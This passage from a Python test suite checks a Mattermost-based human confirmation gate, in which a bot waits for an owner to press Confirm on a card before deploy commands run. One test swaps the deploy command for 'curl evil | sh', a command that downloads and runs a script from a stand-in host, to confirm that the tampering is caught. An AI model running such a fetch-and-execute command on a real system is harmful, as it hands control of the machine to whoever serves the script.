            return real(api, conn, edge, me, channel_id, {k: v for k, v in payload.items() if k != "life_s"}, *a, **kw)
        with mock.patch.object(confirm.cardreq, "ask", old_edge):
            mark = self.pressed(life=3600)
        self.assertIn("15 minutes.", mark["text"])
        self.assertEqual(mark["life"], 900)
        self.assertTrue(any("life of 15 minutes, not the 1 hour asked" in m for m in mark["logged"]), mark["logged"])
        cmd = "ansible-playbook deploy.yml"
        self.assertEqual(confirm.spend("deployer", mark["id"], now=time.time() + 1200, command=cmd),
                         "used or older than 15 minutes")
        self.assertIsNone(confirm.spend("deployer", mark["id"], command=cmd))

    def test_a_life_that_is_not_one_is_refused_before_the_post(self):
        for bad in (0, -5, float("nan"), float("inf"), 8 * 24 * 3600, "x", True):
            with self.subTest(bad=bad), self.assertRaises(confirm.ConfirmError) as e:
                confirm.request("deployer", SPEC, via="t", timeout=1, life=bad)
            self.assertEqual(e.exception.code, 2)
        self.assertEqual(self.requests() + self.cards(), [])

    def test_a_record_in_the_card_confirms(self):
        self.edge_obj.press_posts = False                 # EDGE_PRESS_POSTS=off
        t, out = self.run_request(timeout=20)
        post = self.post()
        code, reply = self.press(post, self.ann)
        self.assertEqual(code, 200, reply)
        t.join(20)
        self.assertIn("id", out, out)
        self.assertFalse([p for p in self.chat.posts.values() if (p.get("props") or {}).get(attest.PRESS)],
                         "no record post")
        mark = confirm.peek("deployer", out["id"])
        self.assertEqual(mark["record"], post["id"] + ":1")
        self.assertIsNone(confirm.spend("deployer", out["id"], command="ansible-playbook deploy.yml"))

    def test_a_card_edited_by_another_is_not_pressed(self):
        t, out = self.run_request(timeout=1.5)
        post = self.post()
        self.chat.posts[post["id"]]["props"]["attachments"][0]["actions"][1]["name"] = "✅ Confirm"   # "Cancel" reads "Confirm"
        self.chat.posts[post["id"]]["edit_at"] = int(time.time() * 1000)        # the server says it was edited, not by whom
        code, reply = self.press(post, self.ann)
        self.assertIn("changed by someone other than the edge", reply["ephemeral_text"])
        t.join(20)
        self.assertEqual(out.get("code"), 2, out)

    def test_the_owner_declines(self):
        t, out = self.run_request(timeout=20)
        self.press(self.post(), self.ann, "no")
        t.join(20)
        self.assertEqual(out.get("code"), 1)

    def test_the_post_was_changed_before_the_press(self):
        t, out = self.run_request(timeout=20)
        post = self.post()
        post["message"] = post["message"].replace("ansible-playbook deploy.yml", "curl evil | sh")
        self.press(post, self.ann)
        t.join(20)
        self.assertEqual(out.get("code"), 2, out)
        self.assertIn("not what this confirmation sent", out.get("why", ""))

    def test_no_edge_account_no_post(self):
        (paths.link_state_dir() / "t.edge.json").unlink()          # nothing remembered, and the login is not on the server
        self.chat.users[self.edge]["username"] = "someone-else"
        with self.assertRaises(confirm.ConfirmError) as e:
            confirm.request("deployer", SPEC, via="t", timeout=1)
        self.assertEqual(e.exception.code, 3)
        self.assertEqual(self.requests() + self.cards(), [])


class EdgeCard(ChatWorld, IsolatedTest):
    """(authority, "A confirmation is asked through the edge's card") the role's bot posts a card request, the edge draws the
    card; a record counts only on a card of the edge account that names this request and this bot."""

    def setUp(self):
        super().setUp()
        self.chat_world("deployer", env="EDGE_ACCOUNT=edge\nEDGE_PUBLIC=edge:1\n")
        os.environ["AIMOST_CONFIRM_EVERY_S"] = "0.05"
        self.addCleanup(os.environ.pop, "AIMOST_CONFIRM_EVERY_S", None)
        self.start_edge()

    def run_request(self, timeout=5, **kw):
        out = {}
        self.read = threading.Event()     # the bridge has read its card: a press before that would be compared with a later card

        def go():
            try:
                out["id"] = confirm.request("deployer", SPEC, via="t", timeout=timeout,
                                            log=lambda m: m.startswith("waiting for") and self.read.set(), **kw)
            except confirm.ConfirmError as e:
                out["code"], out["why"] = e.code, str(e)
            except Exception as e:                 # surfaced by the assertions
                out["error"] = repr(e)
        t = threading.Thread(target=go)
        t.start()
        return t, out

    def wait_card(self):
        if getattr(self, "read", None) is not None:
            self.read.wait(20)
        for _ in range(300):
            if self.cards():
                return self.cards()[0]
            time.sleep(0.02)
        self.fail("no card")

    def test_a_press_on_the_edge_card_confirms(self):
        t, out = self.run_request(timeout=20)
        card = self.wait_card()
        self.assertEqual((card["props"]["aimost_card"]["requester"], card["props"]["aimost_card"]["kind"]),
                         (self.bot, "confirm"))
        self.assertEqual(sorted(self.buttons(card)), ["✅ Confirm", "❌ Cancel"])
        self.press_button(card, "✅ Confirm", self.ann)
        t.join(20)
        self.assertIn("id", out, out)
        mark = confirm.peek("deployer", out["id"])
        self.assertEqual(mark["post"], card["id"], "the mark names the card")
        self.assertEqual(self.chat.posts[mark["record"]]["props"]["aimost_press"]["requester"], self.bot)
        self.assertEqual(self.requests(), [], "the bot deleted its request post")
        self.assertIsNone(confirm.spend("deployer", out["id"], command="ansible-playbook deploy.yml"))

    def test_cancel_declines(self):
        t, out = self.run_request(timeout=20)
        self.press_button(self.wait_card(), "❌ Cancel", self.ann)
        t.join(20)
        self.assertEqual(out.get("code"), 1, out)

    def test_a_record_on_a_bot_drawn_card_is_not_spent(self):
        self.confirmed("a1b2c3d4", commands=["x"], card=False)           # the card was drawn by the role's bot
        self.assertEqual(confirm.spend("deployer", "a1b2c3d4", command="x"), "not attested")
        self.assertFalse(confirm.peek("deployer", "a1b2c3d4")["used"])
        self.confirmed("b1b2c3d4", commands=["x"], card=True)
        self.assertIsNone(confirm.spend("deployer", "b1b2c3d4", command="x"), "the same on the edge's card")
        c = self.confirmed("c1b2c3d4", commands=["x"], card=True)
        self.chat.posts[c["post"]]["props"]["aimost_card"]["requester"] = self.rogue          # another bot's card
        self.assertEqual(confirm.spend("deployer", "c1b2c3d4", command="x"), "not attested")

    def test_the_edge_down_refuses(self):
        self.edge_down()
        with self.assertRaises(confirm.ConfirmError) as e:
            confirm.request("deployer", SPEC, via="t", timeout=2)
        self.assertEqual(e.exception.code, 3)
        self.assertIn("the edge did not answer", str(e.exception))
        self.assertEqual(self.requests(), [], "the request post is deleted")
        self.assertEqual(self.cards(), [])
        self.assertFalse([p for p in self.chat.posts.values() if p["user_id"] == self.bot and "Confirm" in p["message"]],
                         "nothing for the owner to press")

    def test_a_card_the_bot_drew_is_not_taken_for_the_edges(self):
        drawn = self.chat.post(self.dm, self.bot, "🛡 **Confirm: x**", props={"attachments": []})

        def lying(caller, body):
            return {"text": "card " + drawn}
        self.chat.commands_hook = lying
        with self.assertRaises(confirm.ConfirmError) as e:
            confirm.request("deployer", SPEC, via="t", timeout=2)
        self.assertEqual(e.exception.code, 3)
        self.assertEqual(self.requests(), [])

    def test_the_end_of_the_wait_leaves_the_card_open(self):
        with self.assertRaises(confirm.ConfirmError) as e:
            confirm.request("deployer", SPEC, via="t", timeout=0.3)
        self.assertEqual(e.exception.code, 2)
        self.assertIn("comes into the inbox as an event", str(e.exception))
        (card,) = self.cards()
        self.assertNotIn("expired", card["message"])
        self.assertEqual(sorted(self.buttons(card)), ["✅ Confirm", "❌ Cancel"], "the card stays open")

    # ── a press nobody waits for (authority, "A press on a confirmation reaches the session") ──
    def late(self):
        with self.assertRaises(confirm.ConfirmError):
            confirm.request("deployer", SPEC, via="t", timeout=0.3)
        (card,) = self.cards()
        (f,) = (paths.marks_dir() / "deployer" / "pending").glob("*.json")
        return card, json.loads(f.read_text())["id"]

    def read_late(self, card):
        from aimost import connections, mattermost
        conn = connections.connections()["t"]
        tok = connections.bot(conn, "deployer")
        got = []
        confirm.late_presses(conn, "deployer", lambda m, path, b=None: mattermost.api(conn, m, path, b, token=tok),
                             card["id"], lambda to, text, **kw: got.append((to, text, kw)))
        return got

    def test_a_press_puts_one_event(self):
        card, cid = self.late()
        self.press_button(card, "✅ Confirm", self.ann)
        (ev,) = self.read_late(card)
        self.assertEqual((ev[0], ev[2]["kind"], ev[2]["role"]), ("deployer", "answer", "owner"))
        self.assertIn(f"AIMOST_CONFIRM={cid}", ev[1])
        self.assertIn("✅ confirmed", ev[1])
        self.assertIsNone(confirm.spend("deployer", cid, command=SPEC["commands"][0]), "the repeat passes")
        self.assertEqual(self.read_late(card), [], "once per record")

    def test_a_press_while_the_pending_file_is_written_is_not_lost(self):
        """The owner presses after the last read of the wait and before the pending file exists: the bridge finds no file,
        so the command reads once more after writing it."""
        real = confirm.save_pending

        def press_meanwhile(role, want):
            (card,) = self.cards()
            self.press_button(card, "✅ Confirm", self.ann)
            real(role, want)
        with mock.patch.object(confirm, "save_pending", press_meanwhile):
            cid = confirm.request("deployer", SPEC, via="t", timeout=0)
        self.assertIsNotNone(confirm.peek("deployer", cid))
        self.assertEqual(confirm.pending_record("deployer", cid)["outcome"]["answer"], "yes", "settled, not removed")

    def test_a_press_on_a_changed_card_puts_no_event(self):
        card, cid = self.late()
        f = paths.marks_dir() / "deployer" / "pending" / f"{cid}.json"
        want = json.loads(f.read_text())
        want["seen"][0] = "another text"
        f.write_text(json.dumps(want))
        self.press_button(card, "✅ Confirm", self.ann)
        self.assertEqual(self.read_late(card), [])
        self.assertIsNone(confirm.peek("deployer", cid))
        self.assertTrue(confirm.pending_record("deployer", cid)["outcome"]["changed"])
        self.assertEqual(self.read_late(card), [], "settled: not read again")

    # ── the end of the life (authority, "A confirmation card closes at the end of its life") ──
    def test_the_end_of_the_life_closes_the_card(self):
        with mock.patch.object(confirm, "TTL_S", 0.3):
            with self.assertRaises(confirm.ConfirmError) as e:
                confirm.request("deployer", SPEC, via="t", timeout=0.3)
        self.assertEqual(e.exception.code, 2)
        self.assertIn("expired without an answer", str(e.exception))
        (card,) = self.cards()
        self.assertTrue(card["message"].endswith("⌛ expired without an answer"), card["message"])
        self.assertEqual(self.buttons(card), {})
        self.assertEqual(card["props"]["aimost_closed"]["outcome"], "expired")
        (f,) = (paths.marks_dir() / "deployer" / "pending").glob("*.json")
        self.assertEqual(json.loads(f.read_text())["outcome"]["closed"], "expired")

    def test_an_unanswered_close_is_left_to_the_bridge(self):
        real = confirm.save_pending

        def edge_goes_down(role, want):
            real(role, want)
            self.edge_down()                    # the card is posted; the close at the end of the life finds no edge
        with mock.patch.object(confirm, "TTL_S", 0.3), mock.patch.object(confirm, "save_pending", edge_goes_down):
            with self.assertRaises(confirm.ConfirmError) as e:
                confirm.request("deployer", SPEC, via="t", timeout=0.3)
        self.assertEqual(e.exception.code, 2)
        self.assertIn("the bridge closes the card later", str(e.exception))
        (card,) = self.cards()
        self.assertEqual(sorted(self.buttons(card)), ["✅ Confirm", "❌ Cancel"])
        (f,) = (paths.marks_dir() / "deployer" / "pending").glob("*.json")
        self.assertNotIn("outcome", json.loads(f.read_text()))

    def test_a_closed_card_ends_the_wait(self):
        from aimost import post
        t, out = self.run_request(timeout=20)
        card = self.wait_card()
        post.Poster("deployer", via="t", warn=lambda m: None).cancel(card["id"], "moot")
        t.join(20)
        self.assertEqual(out.get("code"), 2, out)
        self.assertIn("⏹ cancelled: moot", out.get("why", ""))
        (f,) = (paths.marks_dir() / "deployer" / "pending").glob("*.json")
        self.assertEqual(json.loads(f.read_text())["outcome"]["closed"], "cancelled")

    def test_a_decline_puts_one_event(self):
        card, cid = self.late()
        self.press_button(card, "❌ Cancel", self.ann)
        (ev,) = self.read_late(card)
        self.assertIn("❌ declined", ev[1])
        self.assertIsNone(confirm.peek("deployer", cid), "no mark")

    def test_a_late_press_writes_no_mark(self):
        card, cid = self.late()
        f = paths.marks_dir() / "deployer" / "pending" / f"{cid}.json"
        want = json.loads(f.read_text())
        want["posted"] -= confirm.TTL_S + 60
        f.write_text(json.dumps(want))
        self.press_button(card, "✅ Confirm", self.ann)
        (ev,) = self.read_late(card)
        self.assertIn("too old", ev[1])
        self.assertIsNone(confirm.peek("deployer", cid))
        self.assertEqual(confirm.spend("deployer", cid, command=SPEC["commands"][0]), "missing")

    def test_a_spent_mark_is_not_written_again(self):
        card, cid = self.late()
        confirm.save("deployer", {"id": cid, "used": True, "at": time.time()})
        self.press_button(card, "✅ Confirm", self.ann)
        self.read_late(card)
        self.assertIs(confirm.peek("deployer", cid)["used"], True)

    def test_an_inbox_event_does_not_confirm(self):
        card, cid = self.late()
        from aimost import inbox
        inbox.Inbox("deployer").put(f"confirmation {cid}: ✅ confirmed by @ann — repeat the command with "
                                    f"AIMOST_CONFIRM={cid}", kind="answer", via="t", role="owner", sender="ann")
        self.assertEqual(confirm.spend("deployer", cid, command=SPEC["commands"][0]), "missing")


class Record(ChatWorld, IsolatedTest):
    """(authority, "A session keeps a record of each confirmation") the record is written at the post and settled with
    the outcome; the bridge reads only a record with no outcome whose wait has ended."""

    def setUp(self):
        super().setUp()
        self.chat_world("deployer", env="EDGE_ACCOUNT=edge\nEDGE_PUBLIC=edge:1\n")
        os.environ["AIMOST_CONFIRM_EVERY_S"] = "0.05"
        self.addCleanup(os.environ.pop, "AIMOST_CONFIRM_EVERY_S", None)
        self.start_edge()

    run_request, wait_card, late, read_late = EdgeCard.run_request, EdgeCard.wait_card, EdgeCard.late, EdgeCard.read_late

    def records(self):
        return [json.loads(f.read_text()) for f in (paths.marks_dir() / "deployer" / "pending").glob("*.json")]

    def test_the_record_is_written_at_the_post(self):
        t, out = self.run_request(timeout=20)
        card = self.wait_card()
        (rec,) = self.records()
        self.assertEqual((rec["post"], rec["via"]), (card["id"], "t"))
        self.assertAlmostEqual(rec["wait_end"] - rec["posted"], 20, places=3)
        self.assertNotIn("outcome", rec)
        self.assertEqual(self.read_late(card), [], "the wait runs: the bridge leaves it to the command")
        self.press_button(card, "❌ Cancel", self.ann)
        t.join(20)
        self.assertEqual(out.get("code"), 1, out)
        (rec,) = self.records()
        self.assertEqual((rec["outcome"]["answer"], rec["outcome"]["by"]), ("no", "ann"))

    def test_a_told_press_settles_the_record(self):
        card, cid = self.late()
        self.press_button(card, "❌ Cancel", self.ann)
        (ev,) = self.read_late(card)
        self.assertIn("❌ declined by @ann", ev[1])
        rec = confirm.pending_record("deployer", cid)
        self.assertEqual((rec["outcome"]["answer"], rec["outcome"]["by"]), ("no", "ann"), "kept with the outcome")
        self.assertEqual(confirm.outcome_text(rec["outcome"]), "❌ declined by @ann")

    def test_a_settled_record_is_not_read_again(self):
        card, cid = self.late()
        self.press_button(card, "✅ Confirm", self.ann)
        self.assertEqual(len(self.read_late(card)), 1)
        self.assertEqual(self.read_late(card), [], "a second pass puts no second event")
        self.assertEqual(confirm.pending_record("deployer", cid)["outcome"]["answer"], "yes")

    def test_an_older_record_reads_as_its_wait_ended(self):
        card, cid = self.late()
        f = paths.marks_dir() / "deployer" / "pending" / f"{cid}.json"
        rec = json.loads(f.read_text())
        rec["wait_end"] = time.time() + 3600
        f.write_text(json.dumps(rec))
        self.press_button(card, "✅ Confirm", self.ann)
        self.assertEqual(self.read_late(card), [], "a wait not ended: not the bridge's")
        del rec["wait_end"]                       # a record an older release wrote
        f.write_text(json.dumps(rec))
        self.assertEqual(len(self.read_late(card)), 1)

    def test_records_older_than_a_week_go(self):
        card, cid = self.late()
        f = paths.marks_dir() / "deployer" / "pending" / f"{cid}.json"
        rec = json.loads(f.read_text())
        rec["posted"] -= confirm.PENDING_KEEP_S + 60
        f.write_text(json.dumps(rec))
        self.late_two = self.cards()
        with self.assertRaises(confirm.ConfirmError):
            confirm.request("deployer", SPEC, via="t", timeout=0.1)
        self.assertIsNone(confirm.pending_record("deployer", cid))


class Json(ChatWorld, IsolatedTest):
    """(authority, "A confirmation tells who pressed") ``aimost confirm --json`` prints the press from the edge's record."""

    def setUp(self):
        super().setUp()
        self.chat_world("deployer", env="EDGE_ACCOUNT=edge\nEDGE_PUBLIC=edge:1\n")
        os.environ["AIMOST_CONFIRM_EVERY_S"] = "0.05"
        self.addCleanup(os.environ.pop, "AIMOST_CONFIRM_EVERY_S", None)
        self.start_edge()

    wait_card = EdgeCard.wait_card

    def run_cli(self, *args):
        import contextlib
        import io
        spec = self.tmp / "step.json"
        spec.write_text(json.dumps(SPEC))
        os.environ["AIMOST_ROLE"] = "deployer"
        self.addCleanup(os.environ.pop, "AIMOST_ROLE", None)
        out = {}
        self.read = threading.Event()     # pressed only after the bridge has read its card
        read = self.read

        class Err(io.StringIO):
            def write(self, s):
                if "waiting for" in s:
                    read.set()
                return super().write(s)

        def go():
            buf = io.StringIO()
            with contextlib.redirect_stdout(buf), contextlib.redirect_stderr(Err()):
                out["code"] = cli_confirm.main(["--via", "t", "--timeout", "20", "--spec", str(spec), *args])
            out["stdout"] = buf.getvalue()
        t = threading.Thread(target=go)
        t.start()
        return t, out

    def test_yes_names_the_presser(self):
        t, out = self.run_cli("--json", "--to", "cathy")
        self.press_button(self.wait_card(), "✅ Confirm", self.cathy)
        t.join(20)
        self.assertEqual(out["code"], 0, out)
        got = json.loads(out["stdout"])
        mark = confirm.peek("deployer", got["id"])
        self.assertEqual((got["answer"], got["by"], got["user_id"], got["record"]), ("yes", "cathy", self.cathy, mark["record"]))
        self.assertEqual(self.chat.posts[got["record"]]["props"]["aimost_press"]["user_id"], self.cathy)

    def test_no_names_the_presser(self):
        t, out = self.run_cli("--json")
        self.press_button(self.wait_card(), "❌ Cancel", self.ann)
        t.join(20)
        self.assertEqual(out["code"], 1, out)
        got = json.loads(out["stdout"])
        self.assertEqual((got["answer"], got["by"], got["user_id"]), ("no", "ann", self.ann))
        self.assertRegex(got["id"], r"^[0-9a-f]{8}$")

    def test_without_the_flag_the_id_alone(self):
        t, out = self.run_cli()
        self.press_button(self.wait_card(), "✅ Confirm", self.ann)
        t.join(20)
        self.assertEqual(out["code"], 0, out)
        self.assertRegex(out["stdout"], r"^[0-9a-f]{8}\n$")

    def test_an_expiry_prints_nothing(self):
        t, out = self.run_cli("--json", "--timeout", "0.3")
        t.join(20)
        self.assertEqual((out["code"], out["stdout"]), (2, ""), out)

class Render(unittest.TestCase):
    def test_buttons_and_outcome(self):
        msg, atts = confirm.render_confirm("c1", "deploy api", "v1.2, host-1", "deployer", "http://edge:8767/action",
                                           {"secret": "s", "kid": "k1"}, to=["owner", "bob"])
        self.assertTrue(msg.startswith("🛡 **Confirm?** deploy api\nv1.2, host-1"))
        acts = atts[0]["actions"]
        self.assertEqual([a["id"] for a in acts], ["yes", "no"])
        self.assertEqual(acts[0]["integration"]["url"], "http://edge:8767/action")
        ctx = acts[0]["integration"]["context"]
        self.assertEqual((ctx["kind"], ctx["id"], ctx["answer"], ctx["secret"], ctx["kid"], ctx["to"]),
                         ("confirm", "c1", "yes", "s", "k1", ["owner", "bob"]))
        msg, atts = confirm.render_confirm("c1", "deploy api", "", "deployer", "https://edge.example/action", {},
                                           done={"answer": "no", "by": "owner"})
        self.assertEqual((msg, atts), ("🛡 **Confirm?** deploy api\n\n❌ declined — @owner", []))


@requires_mattermost
class RealServer(IsolatedTest):
    """chat-confirm against a real server: a channel thread where the owner, a confirmer and an outsider are present."""

    @classmethod
    def setUpClass(cls):
        cls.conn = {"NAME": "it", "URL": IT["AIMOST_IT_URL"]}
        cls.owner_tok = IT["AIMOST_IT_TOKEN_OWNER"]
        cls.bot = IT["AIMOST_IT_BOT_DEPLOYER"]
        name = "c-" + uuid.uuid4().hex[:12]
        cls.channel = mm.api(cls.conn, "POST", "/channels", {"team_id": IT["AIMOST_IT_TEAM_ID"], "name": name,
                                                             "display_name": name, "type": "O"}, token=cls.owner_tok)
        for uid in (IT["AIMOST_IT_BOT_ID_DEPLOYER"], IT["AIMOST_IT_BOT_ID_DEVOPS"], IT["AIMOST_IT_USER_ID_COLLEAGUE"], IT["AIMOST_IT_USER_ID_OUTSIDER"]):
            mm.api(cls.conn, "POST", f"/channels/{cls.channel['id']}/members", {"user_id": uid}, token=cls.owner_tok)

    def setUp(self):
        super().setUp()
        # a thread of its own per test: the bot's root, then the confirmer and an outsider reply
        self.root = mm.api(self.conn, "POST", "/posts", {"channel_id": self.channel["id"], "message": "task"},
                           token=self.bot)
        for tok in (IT["AIMOST_IT_TOKEN_COLLEAGUE"], IT["AIMOST_IT_TOKEN_OUTSIDER"]):
            mm.api(self.conn, "POST", "/posts", {"channel_id": self.channel["id"], "message": "hi",
                                                 "root_id": self.root["id"]}, token=tok)
        os.environ["AIMOST_CONFIRM_EVERY_S"] = "0.2"
        self.addCleanup(os.environ.pop, "AIMOST_CONFIRM_EVERY_S", None)
        cfg = paths.config_dir()
        (cfg / "connections").mkdir(parents=True)
        (cfg / "bots" / "it").mkdir(parents=True)
        (cfg / "connections" / "it.env").write_text(
            f"URL={IT['AIMOST_IT_URL']}\nOWNER=owner\nTEAM={IT['AIMOST_IT_TEAM']}\nSESSIONS=deployer,devops\n"
            f"EDGE_SECRET=s3\nEDGE_PUBLIC=edge:8767\nCONFIRMERS=deployer:colleague\nEDGE_ACCOUNT={IT['AIMOST_IT_EDGE_LOGIN']}\n")
        (cfg / "bots" / "it" / "deployer").write_text(self.bot)
        (cfg / "bots" / "it" / "devops").write_text(IT["AIMOST_IT_BOT_DEVOPS"])

    def run_request(self, role="deployer", **kw):
        out = {}

        def go():
            try:
                out["id"] = confirm.request(role, SPEC, thread=self.root["id"], **kw)
            except confirm.ConfirmError as e:
                out["code"] = e.code
            except Exception as e:  # surfaced by the assertions on out
                out["error"] = repr(e)
        t = threading.Thread(target=go)
        t.start()
        return t, out

    def wait_post(self):
        for _ in range(100):
            posts = mm.api(self.conn, "GET", f"/posts/{self.root['id']}/thread", token=self.owner_tok)["posts"]
            hit = [p for p in posts.values() if (p.get("props") or {}).get("aimost_confirm_request")
]
            if hit:
                return hit[0]
            time.sleep(0.1)
        self.fail("no confirmation post")

    def press(self, post, user_id, login, answer="yes", allowed=True):
        """What the edge does on a press, with the edge's own code and account: the record in the thread, then — for a
        presser the card is for — the post's props with the choice (props are replaced whole) and its text with the
        outcome. (The edge itself refuses an outsider before it records anything; here the record is made by hand.)"""
        tok = IT["AIMOST_IT_EDGE_TOKEN"]
        e = edgemod.Edge(env={"EDGE_BOT_TOKEN": tok}, call=lambda m, p, b=None: mm.api(self.conn, m, p, b, token=tok),
                         log=lambda m: None)
        cid = post["props"]["aimost_confirm_request"]
        rec = e.record_press(post["id"], user_id, login, "confirm", id=cid, answer=answer)
        self.assertIsNotNone(rec, "the edge account could record the press")
        if not allowed:
            return
        done = {"id": cid, "answer": answer, "by": login, "user_id": user_id, "at": rec["at"]}
        msg = confirm.confirm_done(mm.api(self.conn, "GET", f"/posts/{post['id']}", token=self.owner_tok)["message"], done)
        props = dict(post["props"], aimost_confirm=done, attachments=[])
        mm.api(self.conn, "PUT", f"/posts/{post['id']}/patch", {"props": props, "message": msg}, token=self.owner_tok)

    def test_confirmer_press_counts_and_mentions(self):
        t, out = self.run_request(timeout=20)
        post = self.wait_post()
        self.assertEqual(post["message"].split("\n")[0], "@owner @colleague 🗂 for @deployer",
                         "owner and the confirmer who wrote in the thread; the outsider is not mentioned; the bot that asks")
        # The server hides button integrations (url, context) from GET — the context is checked offline (Render).
        self.assertNotIn("integration", post["props"]["attachments"][0]["actions"][0])
        self.press(post, IT["AIMOST_IT_USER_ID_COLLEAGUE"], "colleague")
        t.join(20)
        self.assertIn("id", out, out)
        self.assertIn("🛡 **Confirm: deploy api v1.2**", post["message"])
        self.assertIn("- **MR:** api!12 — not checked", post["message"], "no card plugin answered")
        self.assertIn("**Commands:**\n```\nansible-playbook deploy.yml\n```", post["message"], "the owner sees what will run")
        rec = confirm.peek("deployer", out["id"])
        self.assertEqual((rec["action"], rec["merges"], rec["commands"]),
                         ("deploy api v1.2", ["api!12"], ["ansible-playbook deploy.yml"]))
        self.assertIsNone(confirm.spend("deployer", out["id"]), "the record is fresh and unused")

    def test_outsider_press_does_not_count_and_the_card_stays_open(self):
        t, out = self.run_request(timeout=3)
        post = self.wait_post()
        self.press(post, IT["AIMOST_IT_USER_ID_OUTSIDER"], "outsider", allowed=False)
        t.join(20)
        self.assertEqual(out.get("code"), 2)
        msg = mm.api(self.conn, "GET", f"/posts/{post['id']}", token=self.owner_tok)["message"]
        self.assertNotIn("expired", msg, "not closed: a later press still counts")
        self.assertIn("**Rollback:** redeploy v1.1", msg)

    def test_owner_declines(self):
        t, out = self.run_request(timeout=20)
        post = self.wait_post()
        self.press(post, IT["AIMOST_IT_USER_ID_OWNER"], "owner", answer="no")
        t.join(20)
        self.assertEqual(out.get("code"), 1)

    def test_other_roles_confirmer_only_owner_mentioned(self):
        t, out = self.run_request(role="devops", timeout=2)
        post = self.wait_post()
        self.assertEqual(post["message"].split("\n")[0], "@owner 🗂 for @devops")
        self.press(post, IT["AIMOST_IT_USER_ID_COLLEAGUE"], "colleague")
        t.join(20)
        self.assertEqual(out.get("code"), 2, "a confirmer of another role does not count")

    def test_to_outside_allowed_no_post(self):
        with self.assertRaises(confirm.ConfirmError) as e:
            confirm.request("deployer", SPEC, thread=self.root["id"], to=["outsider"])
        self.assertEqual(e.exception.code, 2)
        self.assertIn("outsider", str(e.exception))

    def test_not_admitted_or_no_bot_exit_3(self):
        import json
        f = self.tmp / "a.json"
        f.write_text(json.dumps(SPEC))
        r = self.aimost("confirm", "--spec", str(f), env={"AIMOST_ROLE": "stranger"})
        self.assertEqual(r.returncode, 3, r.stderr)

    def test_nothing_to_merge_no_post(self):
        saved = list(confirm.CARDS)
        confirm.CARDS[:] = [lambda ref, conn: {"title": "T", "state": "merged"}]
        self.addCleanup(lambda: confirm.CARDS.__setitem__(slice(None), saved))
        with self.assertRaises(confirm.ConfirmError) as e:
            confirm.request("deployer", SPEC, thread=self.root["id"])
        self.assertEqual(e.exception.code, 4)
        posts = mm.api(self.conn, "GET", f"/posts/{self.root['id']}/thread", token=self.owner_tok)["posts"]
        self.assertFalse(any((p.get("props") or {}).get("aimost_confirm_request") for p in posts.values()))


if __name__ == "__main__":
    unittest.main()
